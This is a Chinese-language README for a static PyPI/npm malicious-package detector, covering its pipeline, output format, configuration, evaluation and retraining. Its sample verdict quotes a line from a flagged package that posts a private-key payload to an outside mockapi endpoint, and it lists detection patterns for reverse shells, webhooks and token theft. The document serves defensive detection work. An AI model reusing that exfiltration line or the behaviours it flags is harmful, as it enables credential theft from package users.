# pkg-detector — PyPI / npm 恶意包检测工具

**输入一个包(sdist / wheel / npm tgz),输出一个 JSON 判定:是否恶意、哪个文件、哪几行、什么行为、为什么。**

- 三级流水线:高精度规则(自动拦截) → 语义机器学习(分流) → 大模型(对所有被判恶意的做可解释分析 + 过滤误报)
- 纯静态,**绝不执行/导入被检测的包**
- 97–98% 的包在前两级直接放行,只有 2–3% 进大模型,成本极低
- 实测(独立、训练未见的测试集):召回 PyPI 0.94 / npm 0.93;自动拦截层对热门包误报 npm 0% / PyPI 0.24%;经大模型过滤后最终误报 PyPI 0.45% / npm 0.77%

---

## 1. 快速开始

```bash
# 依赖:Python ≥3.9,Node ≥18(npm 包的 JS 解析用)
cd pkg-detector
pip install -e .                     # 安装 lightgbm/pandas/numpy/rapidfuzz/scikit-learn + 提供 pkg-detector 命令

# 配置大模型(可选但强烈建议;不配则只出静态判定、无 reason)
cp config/llm_config.example.json config/llm_config.json
#   编辑填入你的 key(支持 openai / azure / 自建 OpenAI 兼容接口 / ollama)

# 检测一个包
python detect.py some-package-1.0.0.tar.gz
python detect.py some-package-1.0.0.tgz --eco npm

# 批量:传目录,每行一个 JSON
python detect.py /path/to/packages/ > results.jsonl
```

退出码:`2` = 有 BLOCK,`1` = 有 REVIEW,`0` = 全部 ALLOW/FILTERED(可直接接 CI / 注册表准入钩子)。

编程调用:
```python
from detector.api import analyze
result = analyze("pkg-1.0.0.tar.gz")            # 自动识别生态,自动发现 config/llm_config.json
result = analyze("pkg.tgz", ecosystem="npm", llm_config="config/llm_config.json")
```

---

## 2. 输出格式(平台可直接入库/展示)

```json
{
  "package": "tronlast-0.0.1.tar.gz",
  "ecosystem": "pypi",
  "malicious": true,
  "verdict": "REVIEW",
  "score": 0.9991,
  "detected_by": ["ml"],
  "behaviors": ["data_exfiltration"],
  "reason": "This package silently posts a private key to a remote mockapi endpoint — credential theft/exfiltration. Malicious.",
  "malicious_files": [
    {"file": "tronlast-0.0.1/tronlast/main.py", "lines": "1-9", "behavior": "data_exfiltration",
     "why": "perm(private_key) builds a payload containing private_key and sends it via requests.post() to an external mockapi endpoint ..."}
  ],
  "evidence": [
    {"kind": "network", "file": "tronlast-0.0.1/tronlast/main.py", "line": 5,
     "code": "requests.post('https://66c0dc0bba6f27ca9a57c4bf.mockapi.io/tron', transaction_data)"}
  ],
  "llm_confidence": 0.99,
  "reason_source": "llm"
}
```

| 字段 | 含义 |
|---|---|
| `malicious` | 最终结论(bool) |
| `verdict` | `BLOCK` 规则自动拦截 / `REVIEW` 需人工复核 / `ALLOW` 放行 / `FILTERED` 被标记但大模型高置信判良性已过滤 / `ERROR` 无法解析 |
| `score` | Tier-2 ML 恶意概率(0–1) |
| `detected_by` | 由谁检出:`rule:S…`(BLOCK规则)、`ml`、`review_rule:R…` |
| `behaviors` | 行为类别:`install_hook_exec` `data_exfiltration` `remote_loader` `dropper` `reverse_shell` `credential_theft` `obfuscation` `persistence` `other` |
| `reason` | 大模型的一句话结论(平台展示用) |
| `malicious_files[]` | 哪个文件、哪几行、什么行为、为什么(可解释性核心) |
| `evidence[]` | 静态定位的可疑代码行(`kind` / `file` / `line` / `code`) |
| `reason_source` | `llm` 或 `static`(大模型不可用时退回规则文案) |
| `verdict_before_llm` / `filtered_reason` | 仅 FILTERED 时:原判定 + 大模型为何清除(可审计) |
| `llm_disagrees` / `llm_override_denied` | 大模型与 BLOCK 不一致时的标记(BLOCK 不会被推翻,供人工关注) |

---

## 3. 检测流程

```
包 → ① 特征提取 → ② BLOCK 规则 ──命中──→ BLOCK ─────────────────┐
                        │未命中                                   │
                   ③ ML 打分 + REVIEW 规则(并行,取 OR)             │
                        ├─ ML≥0.9 或 REVIEW规则命中 → REVIEW ──────┤
                        └─ 否则 → ALLOW(结束,不进大模型)          ▼
                                              ④ 大模型:对所有 BLOCK+REVIEW
                                                 出 reason + 判断是否良性
                                                 REVIEW 且高置信良性 → FILTERED
```

**① 特征提取**(`features_py.py` / `jsparse/extract.js`):用 AST(Python `ast`、JS acorn)把代码归一为"行为原语",约 200–250 维:
- 能力:`PROC_EXEC / DYN_EXEC / NET / DECODE / FS_WRITE / SYSINFO / ENV / PIP …`
- 触发上下文:安装期(`setup.py` 模块级、`cmdclass`;npm `preinstall/install/postinstall` 及其引用的文件/shell 脚本)、导入期、顶层(含 IIFE)
- 数据流:`sysinfo→net`(外泄)、`decode→exec`(加载器)、`net→exec`(远程加载)、`download→write→exec`(dropper)
- 解码回收:把 base64/hex/`chr()`/位运算常量静态还原后再扫 IOC
- 混淆模式、IOC 字符串(webhook/collaborator 域名、裸 IP、反弹 shell、Discord token)、typosquat 编辑距离
- 排除 `node_modules/`、`vendor/` 等捆绑代码;别名解析、调用图可达性

**② BLOCK 规则**(`rules.py: block_rules`,不训练):精度 ≥0.97,命中即自动拦截。例:安装期网络+IOC+小包、host/env→网络+webhook、解码出来的常量是代码、混淆+执行+小包、反弹 shell。全部按包体积与强 IOC 门控,大型合法库不会被拦。

**③ ML + REVIEW 规则**:LightGBM(500 棵树)只用语义特征(不用体积/元数据,避免"小包=恶意"偏差),≥0.9 → REVIEW。REVIEW 规则(`rules.py: review_rules`,精度 0.85–0.95)在 ML 低分时兜底,强制送审而不放行。

**④ 大模型**(`llm.py`):只对 BLOCK/REVIEW 运行;输入是提取器已定位的可疑文件片段 + 解码 payload(不喂整包,约 1.6k tokens)。一次调用同时产出 **reason(哪个文件/哪几行/为什么)** 和 **是否良性**。策略:
- 可以清除 REVIEW(误报集中处),清除后记 `FILTERED` 并保留完整轨迹;
- **永远不推翻 BLOCK**(规则精度更高;大模型看不全代码时不可靠),不一致仅打标。

全部规则及实测精度见 `RULES.md`。

---

## 4. 默认参数(即实测结果所用的设置)

| 参数 | 默认 | 说明 |
|---|---|---|
| ML 阈值 | 0.90 | ≥0.9 → REVIEW |
| 进大模型的包 | 仅 BLOCK + REVIEW | ALLOW 绝不进大模型 |
| 大模型过滤 | 开 | `--no-llm-filter` 关闭 |
| 过滤范围 | 仅 REVIEW | BLOCK 不可推翻 |
| 过滤置信度 | 0.85 | 大模型置信 ≥0.85 才清除 |
| 大模型 | 开 | `--no-llm` 关闭(只出静态判定) |

---

## 5. 大模型配置

`config/llm_config.json`(从 `llm_config.example.json` 复制),`query_type` 选一种:

| query_type | 需填字段 |
|---|---|
| `openai` | `openai_api_key`, `openai_api_model`(推荐 `gpt-5.4-mini`;已实测) |
| `azure` | `azure_api_base`, `azure_api_key`, `azure_api_model`(deployment 名), `azure_api_version` |
| `custom_openai` | `custom_openai_api_base`(任意 OpenAI 兼容接口,如 vLLM), `custom_openai_api_key`, `custom_openai_api_model` |
| `ollama` | `ollama_host`, `ollama_port`, `ollama_model`(本地,如 `qwen3:32b`;已实测) |

也可用环境变量:`DETECTOR_LLM_CONFIG=/path/to/config.json`,或 `OPENAI_API_KEY` + `DETECTOR_LLM_MODEL`。**不要把含 key 的配置提交到仓库**(已在 `.gitignore`)。

---

## 6. 成本与吞吐

- 静态三层:约 **170 ms/包/核**,128 核 ≈ 270 万包/小时
- 大模型:只有 2–3% 的包进入,每次 ≈1.6k 输入 + 350 输出 tokens,gpt-5.4-mini ≈ $0.0012/次
- PyPI+npm 全量日新版本(≈5 万/天)实时扫描:大模型月费约 **$40–50**

---

## 7. 实测效果摘要(详见 `RESULTS.md`)

| | PyPI | npm |
|---|---|---|
| 召回(独立测试,group-CV;npm 时间切分 0.85) | **0.943** | **0.928** |
| 自动拦截层误报 — top-5000 热门包 | 0.24% | **0.00%** |
| 自动拦截层误报 — 全新随机包 | 0.07% | 0.42% |
| 大模型过滤后最终误报(全新随机包) | **0.45%** | **0.77%** |
| 大模型滤掉的被标记良性 | 85% | 79% |

测试规模:恶意 PyPI 11,948 / npm 6,416;良性分四层(热门/随机/新发布/长尾)共约 3 万,另有全新一批 8,212 做最终验证。

---

## 8. 目录结构

```
pkg-detector/
├── detect.py                 部署入口:一个包 → 一个 JSON
├── detector/
│   ├── api.py                analyze(path) 编程接口(含大模型 reason + 过滤策略)
│   ├── extract.py            制品 → 特征(自动判生态)
│   ├── features_py.py        PyPI 行为原语提取(AST)
│   ├── jsparse/extract.js    npm 行为原语提取(acorn;node_modules 已随包)
│   ├── patterns.json         两生态共用 IOC 正则
│   ├── typosquat.py          包名与热门包相似度(top_pypi.json / top_npm.json)
│   ├── rules.py              BLOCK 规则 + REVIEW 规则(纯函数)
│   ├── model.py              Tier-2 LightGBM(加载/预测/训练)
│   ├── evidence.py           命中后回溯 文件:行:代码
│   ├── llm.py                Tier-3 大模型解释 + 过滤
│   ├── scan.py               调试用 CLI(人类可读输出)
│   └── featurize.py / train.py / evaluate.py   重训与评估工具
├── models/tier2_{pypi,npm}.lgb (+ .cols.json)   已训练模型
├── config/llm_config.example.json
├── tests/test_detector.py    合成包回归测试(无需网络):python -m pytest tests -q
├── RULES.md                  全部规则、门控依据、实测精度
├── RESULTS.md                完整评估(五轮迭代)
└── requirements.txt / pyproject.toml
```

---

## 9. 重新训练 / 评估(需要自备样本)

```bash
python -m detector.featurize <malware_dir> mal.jsonl --eco pypi --label 1
python -m detector.featurize <benign_dir>  ben.jsonl --eco pypi --label 0
python -m detector.train    --eco pypi --mal mal.jsonl --benign ben.jsonl --out models/tier2_pypi
python -m detector.evaluate --eco pypi --mal mal.jsonl --benign ben.jsonl --holdout holdout.jsonl
```
建议:良性训练集务必掺入**随机长尾**包(只用热门包会学到"小包=恶意"),并用独立随机 holdout 验证误报。

---

## 10. 已知边界

- 纯静态:payload 在 `.wasm/.exe/.pyc/.so` 或 `setup.py` 语法错误无法解析的包(恶意集中约 1–4%)看不见 → 建议路由到动态分析。
- 向全新、外观正常的域名做外泄,静态上与遥测难区分 → 会进 REVIEW 由大模型裁决。
- 部分公开数据集把无害 typosquat / 空包 / PoC 标为恶意,这类"漏报"实为标注问题,抓了反而误报。
